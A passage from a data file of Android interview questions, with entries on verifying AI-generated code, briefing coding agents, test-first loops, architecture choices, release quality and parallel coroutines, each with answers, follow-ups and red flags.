    answer: `- Great for boilerplate, tests, pattern-based migrations and explaining code; weak on new/deprecated APIs, concurrency and conventions
- Give it context (AGENTS.md, existing patterns, tool access) and work in small steps it verifies with build, tests and lint
- You own what you merge: review like a junior's PR, keep CI gates, verify new dependencies, never paste secrets`,
    followUp: `**Follow-up:** An assistant adds a Gradle dependency you have never heard of. What do you check?
> That it exists on the expected repository under the exact group/artifact, is maintained, has a compatible licence and version, and is actually needed — models sometimes invent plausible package names, and attackers register them.

**Follow-up:** How do you use Gemini in Android Studio, Copilot and Claude Code effectively?`,
    redFlags: `- Merges large AI-generated diffs without reading them because "the tests pass"
- Pastes API keys or production data into a chat assistant
- Treats AI output as authoritative on API availability without checking the docs`,
  },
  {
    id: 'tech-220',
    type: 'technical',
    num: 220,
    difficulty: 'M',
    star: false,
    section: 'AI & Tooling',
    title: 'How do you brief an AI coding agent so its output is easy to verify?',
    tags: [ 'ai', 'tooling', 'coding-assistants', 'prompting', 'verification' ],
    related: [ 'tech-219', 'tech-221', 'tech-223' ],
    keyPoints: `- **Most bad AI output is a bad brief.** The model fills every gap with a plausible default — often an outdated library, a different architecture or a scope you did not ask for. Verification starts with a brief that says what "correct" means.
- **A good brief has five parts**:
  - **goal**: the user-visible outcome, not just "fix the bug"
  - **context**: the files/modules involved and an *existing example to copy* ("follow \`OrderRepository\`'s pattern")
  - **constraints**: libraries and versions in use, what must not change (public API, DB schema), no new dependencies without asking
  - **acceptance criteria**: the checks that prove it works — a failing test that must pass, a command (\`./gradlew :feature:orders:testDebugUnitTest lint\`), a screen to look at
  - **output shape**: small diff, list of files touched, and a summary of assumptions it made
- **Durable context goes in the repo**, not every prompt: an instructions file (e.g. \`AGENTS.md\`) with build/test commands, module layout and conventions.
- **Plan before code** for anything non-trivial: ask for a plan, correct it (cheap), then let it implement (expensive to correct afterwards).
- **One change per task.** A 2,000-line diff touching ten concerns cannot be reviewed; three 150-line diffs can.
- **Ask it to surface uncertainty**: "list anything you assumed or could not verify" turns hidden guesses into a review checklist.
- **Iterate on evidence, not adjectives**: paste the actual compiler error, test failure or screenshot instead of "it doesn't work".`,
    answer: `- Gaps in the brief get filled with plausible defaults, so define "correct" up front
- Brief = goal, context (files + an existing pattern to copy), constraints, runnable acceptance criteria, small-diff output with stated assumptions
- Keep durable rules in an AGENTS.md, plan before coding, one change per task, feed back real errors`,
    followUp: `**Follow-up:** The agent "fixed" a crash by wrapping the call in \`try/catch\` and swallowing the exception. What was missing from your brief?
> Acceptance criteria and constraints: the brief should say the root cause must be fixed, exceptions must not be swallowed, and include a test reproducing the crash that must pass for the right reason. Ask for the root-cause explanation before the patch.`,
    redFlags: `- Prompts "add caching to the app" with no files, constraints or definition of done
- Lets one task sprawl into a huge mixed diff
- Responds to failures with "still broken, try again" instead of the actual error`,
  },
  {
    id: 'tech-221',
    type: 'technical',
    num: 221,
    difficulty: 'M',
    star: true,
    section: 'AI & Tooling',
    title: 'How do you verify AI-generated Android code before merging?',
    tags: [ 'ai', 'verification', 'code-review', 'coding-assistants', 'quality' ],
    related: [ 'tech-219', 'tech-222', 'tech-223', 'tech-224', 'tech-225', 'tech-89' ],
    keyPoints: `- **Mindset**: AI code is *plausible by construction* — it compiles and reads well, so bugs hide where reviewers skim. Review it more carefully than a colleague's PR, not less.
- **1. Read the whole diff yourself.** Can you explain every line? Anything you cannot explain does not merge. Watch for files it touched that the task did not need.
- **2. Machine gates first**: it compiles, all tests pass, Android Lint / detekt / ktlint clean, no new warnings suppressed (\`@Suppress\`, \`@SuppressLint\`, \`!!\` added to silence the compiler).
- **3. Android hot spots** — where plausible code is most often wrong:
  - **lifecycle**: collecting flows without \`repeatOnLifecycle\`, \`GlobalScope\`, holding a \`Context\`/\`View\` in a long-lived object (leaks)
  - **threading**: blocking I/O on the main thread, missing \`withContext(Dispatchers.IO)\`, swallowed \`CancellationException\`
  - **state**: lost on rotation or process death, \`remember\` where \`rememberSaveable\`/\`ViewModel\` was needed
  - **errors**: \`catch (e: Exception)\` that hides failures, empty error branches, no retry/empty states
  - **security**: secrets in code, \`exported=true\`, cleartext traffic, disabled certificate checks
- **4. APIs and dependencies**: every unfamiliar API and library checked against official docs for your \`minSdk\`/\`targetSdk\` and library versions — deprecated or invented APIs are common (see the next question).
- **5. Behaviour, not just build**: run it — happy path, error path, rotation, process death ("Don't keep activities"), offline, large font, dark mode, TalkBack.
- **6. Tests that mean something**: new behaviour has a test that *fails without the change*, and the AI did not weaken existing tests to make them pass.
- **7. Fit**: matches the module's architecture and naming; no duplicated helper that already exists in the codebase.

\`\`\`kotlin
// AI-generated: compiles, demo works — keeps collecting while the app is in the background
lifecycleScope.launch {
    viewModel.state.collect { render(it) }
}

// Reviewed: collection stops below STARTED and restarts when visible
viewLifecycleOwner.lifecycleScope.launch {
    viewLifecycleOwner.repeatOnLifecycle(Lifecycle.State.STARTED) {
        viewModel.state.collect { render(it) }
    }
}
\`\`\``,
    answer: `- Read and be able to explain every line; reject scope creep; run compile, tests, Lint/detekt with no new suppressions
- Check Android hot spots (lifecycle, threading, state survival, error handling, security) and verify unfamiliar APIs against docs
- Run the real behaviour (errors, rotation, process death, offline, a11y) and require tests that fail without the change`,
    followUp: `**Follow-up:** All tests are green on the AI's PR. Why is that not enough?
> Green only proves the code satisfies the tests that exist. The AI may have edited or weakened tests, added tests that assert nothing meaningful, or changed code no test covers. Check the test diff first, and confirm new tests fail on the old code.

**Follow-up:** What goes on your checklist when you verify AI-generated code?`,
    redFlags: `- "It compiles and the tests pass, so it's fine"
- Accepts \`@Suppress\`, \`!!\` or a broad \`catch\` that the AI added to make errors disappear
- Never runs the feature on a device before merging`,
  },
  {
    id: 'tech-222',
    type: 'technical',
    num: 222,
    difficulty: 'M',
    star: true,
    section: 'AI & Tooling',
    title: 'How do you catch hallucinated APIs in AI output?',
    tags: [ 'ai', 'verification', 'hallucination', 'documentation', 'deprecation', 'jetpack' ],
    related: [ 'tech-221', 'tech-199', 'tech-200', 'tech-197', 'tech-205' ],
    keyPoints: `- **Why it happens**: a model's knowledge stops at a training cutoff and reflects what was *common* on the internet — so it confidently recommends the popular old way, and blends similar APIs into ones that do not exist (wrong parameter names, a method from a different library version).
- **Typical Android traps**:
  - \`onBackPressed()\` overrides instead of \`OnBackPressedCallback\` / predictive back
  - \`window.statusBarColor\` — has no effect once you target SDK 35 and are edge-to-edge
  - kapt instead of KSP, \`kotlinOptions\` instead of \`compilerOptions\`, a separate Compose compiler version on Kotlin 2.x
  - \`AsyncTask\`, \`startActivityForResult\`, \`LocalBroadcastManager\` in new code
  - invented Gradle coordinates or versions that were never published
- **Verification moves**:
  - **compile against your real versions** — a hallucinated method fails immediately; a deprecated one shows a warning (keep \`-Werror\` / "warnings as errors" for deprecations on new code if you can)
  - **check the primary source**: developer.android.com reference + "Added in API level", the AndroidX release notes, the Kotlin "What's new" page — not a blog or another AI
  - **check behaviour changes** for your \`targetSdk\` — an API can exist and still be ignored or restricted
  - **ask the model for its source**, then open the link yourself; a missing or wrong link is a signal, not proof
  - **for dependencies**: confirm the artifact exists on Maven Central/Google Maven, its latest version and its maintenance status
- **Reduce the rate**: give the agent the docs (paste the API page, or connect a docs tool via MCP), state your versions in the brief/AGENTS.md, and ask "is this API deprecated as of targetSdk 35?" explicitly.
- **Verify reasoning too**: for "why" explanations (e.g. how a GC or a lock works), cross-check one claim with a minimal experiment or the source code; fluent explanations are not evidence.`,
    answer: `- Models recommend what was common before their cutoff and blend APIs into ones that don't exist
- Compile against your real versions, treat deprecation warnings as errors, and check official reference/release notes and targetSdk behaviour changes
- Confirm dependencies exist and are maintained; give the agent docs and your versions up front`,
    followUp: `**Follow-up:** The AI says an API "was added in API 33", your \`minSdk\` is 26. How do you check and handle it?
> Look up "Added in API level" on the reference page; Lint's \`NewApi\` check also flags it. Then use the AndroidX compat wrapper if one exists, or guard with \`Build.VERSION.SDK_INT\` and provide a fallback.

**Follow-up:** How do you catch outdated advice, especially for fast-moving Android and Jetpack APIs?`,
    redFlags: `- Trusts the AI's version numbers or "added in" claims without checking
- Verifies one AI's answer by asking another AI
- Ignores deprecation warnings in freshly generated code`,
  },
  {
    id: 'tech-223',
    type: 'technical',
    num: 223,
    difficulty: 'M',
    star: true,
    section: 'AI & Tooling',
    title: 'Why is test-first the best way to verify AI-generated code?',
    tags: [ 'ai', 'verification', 'tdd', 'testing', 'coding-assistants' ],
    related: [ 'tech-221', 'tech-224', 'tech-23', 'tech-61', 'tech-144' ],
    keyPoints: `- **Tests written after the code by the same AI tend to test what the code *does*, not what it *should* do** — they encode the bug. A test you own up front is an independent spec the AI cannot quietly reshape.
- **The loop**:
  1. you (or the agent, reviewed by you) write a test that captures the requirement or reproduces the bug
  2. **run it and see it fail for the right reason** — a test that passes before the change proves nothing
  3. the agent implements until it passes, running the tests itself
  4. confirm it did **not edit the test** to get green (review the test diff separately, or mark test files read-only in the brief)
  5. refactor with the tests as a safety net
- **For bugs**: "write a failing test that reproduces the crash, show me it failing, then fix" — this also proves the AI understood the root cause.
- **Keep tests at the right level**: fast JVM tests with fakes for ViewModels/repositories (\`runTest\`, a \`TestDispatcher\`, a fake repository), Compose UI tests for behaviour, not snapshot dumps nobody reads.
- **Specify edge cases yourself** — empty list, error, timeout, cancellation, duplicate tap — that is exactly where AI implementations are thinnest.

\`\`\`kotlin
// Written and seen failing BEFORE asking the agent to implement
@Test
fun \`retry after network error shows content\`() = runTest {
    val repo = FakeOrdersRepository(failFirstCall = true)
    val vm = OrdersViewModel(repo)

    vm.load()
    assertEquals(OrdersUiState.Error, vm.state.value)

    vm.retry()
    assertEquals(OrdersUiState.Content(repo.orders), vm.state.value)
}
\`\`\``,
    answer: `- Tests written after the code by the same AI encode its bugs; a test you own first is an independent spec
- Loop: write test → see it fail for the right reason → agent implements and runs tests → check it didn't edit the test
- For bugs, demand a failing reproduction first; you specify the edge cases`,
    followUp: `**Follow-up:** The agent says "all tests pass" but you see it changed an assertion from \`Error\` to \`Loading\`. What now?
> Reject the change: the requirement did not move, the implementation did. Restate that tests are read-only, and ask it to make the original assertion pass or explain why the requirement itself is wrong — that is a conversation with you, not a silent edit.

**Follow-up:** How do you run a test-first verification loop with an AI agent?

**Asked as: Why is writing the test first the strongest way to verify AI-generated code, and how do you run that loop with an agent?**`,
    redFlags: `- Asks the AI to "write the code and tests" in one go and trusts both
- Never sees a new test fail before the fix
- Doesn't diff the test files on an AI-authored PR`,
  },
  {
    id: 'tech-224',
    type: 'technical',
    num: 224,
    difficulty: 'H',
    star: false,
    section: 'AI & Tooling',
    title: 'How do you verify that AI-written tests actually test something?',
    tags: [ 'ai', 'verification', 'testing', 'mutation-testing', 'coverage' ],
    related: [ 'tech-223', 'tech-221', 'tech-61', 'tech-144' ],
    keyPoints: `- **Common hollow-test patterns in AI output**:
  - asserts only "not null" or that a function "was called", never the result
  - the **mock returns the expected value and the test asserts that same value** — it tests the mock
  - mocks the class under test, or so much of it that no real logic runs
  - duplicates the production logic inside the test to compute the "expected" value
  - happy path only; catches the exception it should be asserting on; \`Thread.sleep\` or no \`runTest\`, making it flaky
  - snapshot/golden files generated and accepted without anyone looking at them
- **Checks**:
  - **break the code on purpose**: flip a condition, return early, drop a line — at least one test must fail. Doing this a few times by hand is a quick mutation test; **PIT** (pitest) automates it for JVM code
  - **coverage is necessary, not sufficient**: a line can be executed and never asserted on — use coverage (JaCoCo/Kover) to find untested branches, mutation score to judge test strength
  - **read the assertions first**: do they state the requirement in domain terms (\`Content(orders)\`) rather than implementation details?
  - **prefer fakes over mocks** for repositories/data sources so the test exercises real behaviour
  - **run them repeatedly** (and in random order) to expose flakiness before it lands in CI
- **Ask the agent the right way**: "list the behaviours these tests cover and which bug each would catch" — gaps in that list are gaps in the suite.`,
    answer: `- Watch for hollow tests: asserting the mock's own return value, not-null-only checks, mocking the subject, happy path only
- Break the code on purpose (manual or PIT mutation testing) — some test must fail; coverage alone proves execution, not assertion
- Prefer fakes over mocks, assert in domain terms, and rerun to catch flakiness`,
    followUp: `**Follow-up:** Coverage went from 40% to 85% after the AI added tests. Is the code better tested?
> Not necessarily — coverage counts executed lines, not checked behaviour. Run a mutation test or flip a few conditions by hand; if the tests stay green, the coverage is hollow.`,
    redFlags: `- Uses coverage percentage as proof of test quality
- Accepts tests where the expected value comes from the same mock setup
- Commits generated snapshot files without reviewing them`,
  },
  {
    id: 'tech-225',
    type: 'technical',
    num: 225,
    difficulty: 'M',
    star: false,
    section: 'AI & Tooling',
    title: 'How do you verify an AI-built feature actually works on a device?',
    tags: [ 'ai', 'verification', 'manual-testing', 'accessibility', 'compose' ],
    related: [ 'tech-221', 'tech-199', 'tech-147', 'tech-138' ],
    keyPoints: `- **"Done" from an agent means "I believe it's done".** It usually has not run the app, and it cannot see the screen unless you give it a way to. Green build ≠ working feature.
- **Run the real flow** on an emulator *and* a physical device:
  - happy path end-to-end, from a cold start, with real (or staging) data
  - **error/empty/loading** states: airplane mode, slow network (emulator network throttling), server 500, empty list
  - **configuration change** (rotate, resize, dark mode, font scale 200%) and **process death** (Developer options → "Don't keep activities", or \`adb shell am kill\` in the background)
  - **back and navigation**: system back, predictive back, deep link into the screen
  - **edge-to-edge**: nothing under the status bar, navigation bar, cutout or keyboard
  - **accessibility**: TalkBack reads sensible labels, touch targets ≥ 48dp, Accessibility Scanner clean
- **Use tools, not just eyes**: Logcat for swallowed exceptions and StrictMode violations, Layout Inspector / recomposition counts for over-recomposition, the Network Inspector or a proxy for the requests actually sent, LeakCanary for leaks.
- **Compare against the requirement**, not the AI's summary — re-read the ticket/design and tick each criterion; agents often build 90% and describe it as 100%.
- **Let the agent verify too, with evidence**: give it a way to run instrumented/Compose UI tests or capture screenshots, and require output (test report, screenshot) rather than "verified".`,
    answer: `- An agent's "done" is a claim — run the flow yourself on emulator and device, from a cold start
- Exercise error/empty/offline states, rotation, process death, back/deep links, edge-to-edge and TalkBack; watch Logcat, Layout Inspector, LeakCanary
- Check each acceptance criterion against the ticket, and require evidence (test report, screenshot) from the agent`,
    followUp: `**Follow-up:** Everything works until you enable "Don't keep activities", then the screen comes back empty. What did the AI likely miss?
> State that only lived in memory — a \`remember\` instead of \`rememberSaveable\`, or ViewModel state not restored through \`SavedStateHandle\` — and no re-fetch on restore. Persist the minimal state (ids, query) and reload the rest.

**Follow-up:** What does it mean when the AI says the build is green but the feature is untested?`,
    redFlags: `- Takes "implemented and verified" from the agent at face value
- Tests only the happy path on one emulator
- Never checks Logcat for exceptions the code swallowed`,
  },
  {
    id: 'tech-226',
    type: 'technical',
    num: 226,
    difficulty: 'M',
    star: true,
    section: 'Engineering',
    title: 'How do you turn a product idea into an Android technical plan?',
    tags: [ 'requirements', 'planning', 'offline', 'architecture', 'staff', 'truecaller' ],
    related: [ 'tech-45', 'tech-74', 'tech-46', 'tech-149', 'behav-26', 'behav-81' ],
    keyPoints: `- **Requirements — talk to the right people first**: PM (goal, success metric), design (user journeys, states), backend (API contracts, rate limits), data/analytics (events), security/legal (PII, consent). Write down what "done" means as measurable outcomes.
- **Functional vs non-functional**: list the must-have journeys, then NFRs — latency/startup budget, data freshness, battery and data usage, min SDK and low-end devices, accessibility, privacy.
- **Offline is a requirement, not an afterthought** — decide per journey:
  - what must work with no network (read? write?), and how stale data may be
  - **source of truth**: local DB (Room) that the UI observes; network only refreshes it
  - **writes offline**: queue them (outbox table + WorkManager with a network constraint), idempotency keys, conflict policy (last-write-wins, server-wins, merge)
  - sync triggers: app start, push, periodic, pull-to-refresh
- **Top architecture considerations** (architecture, not just delivery constraints):
  1. **Layering + single source of truth** — UI → ViewModel (one \`UiState\`) → repository → local/remote data sources; UDF
  2. **Modularisation** — feature modules for build speed and team ownership; fit the existing app's structure instead of fighting it (XML vs Compose, existing navigation)
  3. **Testability** — DI (Hilt), interfaces at the data boundary, fakes
  4. **Observability and rollout** — analytics, crash/ANR monitoring, feature flags for staged release
- **Delivery constraints** shape *how fast*, not *what*: team size and familiarity, existing stack, deadlines, iOS parity.
- **Turn it into a plan**: one-page spec/HLD → ADR for contested choices → early review with stakeholders → thin vertical MVP slice (one journey end-to-end, offline included) → milestones with risks called out (unknown APIs, migrations) → estimate per milestone.`,
    answer: `- Gather goals, journeys and NFRs from PM, design and backend; decide per journey what works offline, the source of truth and the sync/conflict policy
- Architecture: layered UDF with a local DB as source of truth, modules that fit the existing app, DI for testability, monitoring + feature flags
- Write a short HLD/ADR, get early buy-in, ship a thin end-to-end slice first, then milestones with named risks`,
    followUp: `**Follow-up:** The user edits data offline on two devices. What happens when both come online?
> Pick an explicit conflict policy per entity: last-write-wins with server timestamps for low-value fields, server-wins plus a "your change was overwritten" notice, or field-level merge. Send idempotency keys so retries never double-apply, and version each record so the server can detect the conflict.

**Follow-up:** What makes a plan concrete when starting a new app, including offline?`,
    redFlags: `- Starts coding or picks libraries before stating the goal and success metric
- Treats offline as "we'll cache the response" with no source of truth, write queue or conflict policy
- Lists only delivery constraints (min SDK, team size) as "architecture considerations"
- No plan for rollout, monitoring or a first thin slice`,
  },
  {
    id: 'tech-227',
    type: 'technical',
    num: 227,
    difficulty: 'M',
    star: false,
    section: 'Architecture',
    title: 'How do you choose an architecture pattern for a project?',
    tags: [ 'architecture', 'mvvm', 'mvi', 'decision-making', 'adr', 'truecaller' ],
    related: [ 'tech-157', 'tech-75', 'tech-46', 'tech-45' ],
    keyPoints: `- **Decide on criteria, not fashion.** State them up front:
  - **Screen complexity**: many interdependent inputs (network + user input + background updates) → MVI's single reducer pays off; simple forms → MVVM with one \`UiState\` is enough
  - **Consistency and debuggability needs**: replayable, loggable state favours MVI
  - **Team familiarity and review capacity**: a pattern reviewers don't know slows every PR
  - **Existing codebase**: consistency beats a local optimum — follow the app's pattern, navigation and DI choices unless there is a migration plan
  - **Cross-platform parity**: if iOS mirrors the architecture, pick something both can express
- **New app**: default to Google's recommended architecture (UI layer with UDF + \`StateFlow<UiState>\`, data layer with repositories, optional domain layer) — effectively MVVM with a single state; add an intent/reducer layer only on complex screens.
- **Existing app**: don't rewrite. New features follow the existing pattern; to move (XML/MVVM → Compose/MVI), go screen by screen: single \`UiState\` first, then intents, behind an agreed ADR.
- **Make it a team decision**: write an ADR (context, options, decision, consequences), prototype one screen, get early buy-in from leads and adjacent teams.
- **Revisit**: name the signal that would change the decision (e.g. state bugs from scattered streams → move that screen to MVI).`,
    answer: `- Choose on stated criteria: screen complexity, consistency/debuggability needs, team familiarity, the existing codebase and iOS parity
- New app: Google's recommended UDF architecture (MVVM with a single UiState), adding MVI reducers only where state is interdependent
- Existing app: follow the current pattern and migrate screen by screen behind an ADR with early buy-in`,
    followUp: `**Follow-up:** A senior engineer wants to rewrite the whole app to MVI. How do you respond?
> Ask what problem it solves and for the evidence (state bugs, test pain). Propose one pilot screen with measurable criteria, an ADR and an incremental path; a big-bang rewrite stalls feature work and rarely finishes.`,
    redFlags: `- Picks the newest pattern by default without criteria
- Proposes rewriting an existing app's architecture for a single feature
- Can't name what MVI adds over MVVM with a single state`,
  },
  {
    id: 'tech-228',
    type: 'technical',
    num: 228,
    difficulty: 'M',
    star: true,
    section: 'Engineering',
    title: 'Beyond writing code, how do you keep an Android app\'s quality and robustness high?',
    tags: [ 'quality', 'ci', 'code-review', 'monitoring', 'release', 'truecaller' ],
    related: [ 'tech-144', 'tech-84', 'tech-116', 'tech-9', 'behav-10' ],
    keyPoints: `- **Before merge — automated gates in CI** on every PR: build, unit tests, lint/detekt/ktlint, a few UI tests on critical journeys, dependency and API-compatibility checks. Fail fast; never "fix later".
- **Code review as a design check**: at least one reviewer; check state handling, threading, error paths, accessibility and tests — not just style. Keep PRs small so review is real.
- **Test strategy**: a pyramid — many fast unit tests on ViewModels/repositories with fakes, fewer integration tests, a handful of end-to-end journeys.
- **Before release**: release checklist, QA on low-end devices and edge cases (offline, rotation, process death), Macrobenchmark/startup checks against a budget.
- **Rollout**: Play staged rollout (1% → 10% → 100%), **feature flags** with a kill switch, server-driven config so a bad feature can be turned off without a release.
- **In production — observe**: crash and ANR reporting (Crashlytics, Play vitals) with alerts on rate spikes, performance monitoring, analytics funnels that confirm the feature behaves as specced, structured logs for triage.
- **Close the loop**: post-incident reviews, a regression test for every escaped bug, quality metrics (crash-free users, ANR rate) as team goals.
- **Documentation**: ADRs, module READMEs and contributor/agent guides, so constraints aren't only in leads' heads.`,
    answer: `- Gate every PR in CI (tests, lint/detekt, build) and use code review as a design check on small PRs
- Release safely: staged rollout, feature flags with a kill switch, checks on low-end devices and startup budgets
- Watch production: crash/ANR alerts, performance and analytics funnels; add a regression test for every escaped bug`,
    followUp: `**Follow-up:** Crash-free users drops from 99.8% to 99.1% a day after a 10% rollout. What do you do?
> Halt the staged rollout (or flip the feature flag), group crashes by version and stack, check whether the new version or a server change caused it, fix it with a regression test, then resume the rollout.`,
    redFlags: `- Equates quality with "we have unit tests"
- No production monitoring or way to turn a feature off without a release
- Ships to 100% at once`,
  },
  {
    id: 'tech-229',
    type: 'technical',
    num: 229,
    difficulty: 'M',
    star: false,
    section: 'Concurrency',
    title: 'How do you fetch three sources in parallel and update the UI once?',
    tags: [ 'coroutines', 'async', 'parallel', 'structured-concurrency', 'state', 'truecaller' ],
    related: [ 'tech-16', 'tech-158', 'tech-77', 'tech-113', 'tech-46' ],
    keyPoints: `- **Run them in parallel inside one scope**, in the repository or use case:

\`\`\`kotlin
suspend fun loadDashboard(): Dashboard = coroutineScope {
    val profile = async { api.profile() }
    val feed = async { api.feed() }
    val ads = async { api.ads() }
    Dashboard(profile.await(), feed.await(), ads.await())
}
\`\`\`

- **One UI update**: the ViewModel calls it once and sets a single \`UiState\` (\`_state.update { it.copy(dashboard = result, loading = false) }\`) — no source touches the UI on its own.
- **Failure semantics — choose explicitly**:
  - \`coroutineScope\`: if one fails, the others are **cancelled** and the exception propagates — all-or-nothing
  - \`supervisorScope\` + \`runCatching\` per call (or \`Result\`): partial success — show the screen with an error slot for the missing piece
- **Races**: independent calls share no mutable state, so there is nothing to lock. If results feed shared state, combine first and write once; use \`Mutex\` only for shared mutable state updated from several coroutines (e.g. a token refresh).
- **Streams instead of one-shots**: if the sources are \`Flow\`s, \`combine(a, b, c) { … }\` emits one combined state whenever any of them changes.
- **Lifecycle**: launch in \`viewModelScope\` so leaving the screen cancels all three; add \`withTimeout\` if one source can be slow.`,
    answer: `- \`async\` the three calls inside \`coroutineScope\`, await them together and build one result
- Emit a single \`UiState\` from the ViewModel; independent calls need no lock — combine first, then write once
- Pick failure semantics: \`coroutineScope\` cancels siblings (all-or-nothing); \`supervisorScope\` + per-call \`Result\` gives partial results`,
    followUp: `**Follow-up:** Why not \`GlobalScope.async\` for each call?
> It breaks structured concurrency: the calls outlive the screen, a failure doesn't cancel siblings, and errors can stay hidden until \`await\`. Keep them children of a scope tied to the caller.

**Follow-up:** What needs to happen so data fetched from network sources updates the UI exactly once, and how do you avoid races?`,
    redFlags: `- Launches three separate coroutines that each update the UI
- Awaits each \`async\` right after creating it, making the calls sequential
- Can't say what happens to the other calls when one fails`,
  },
]
);
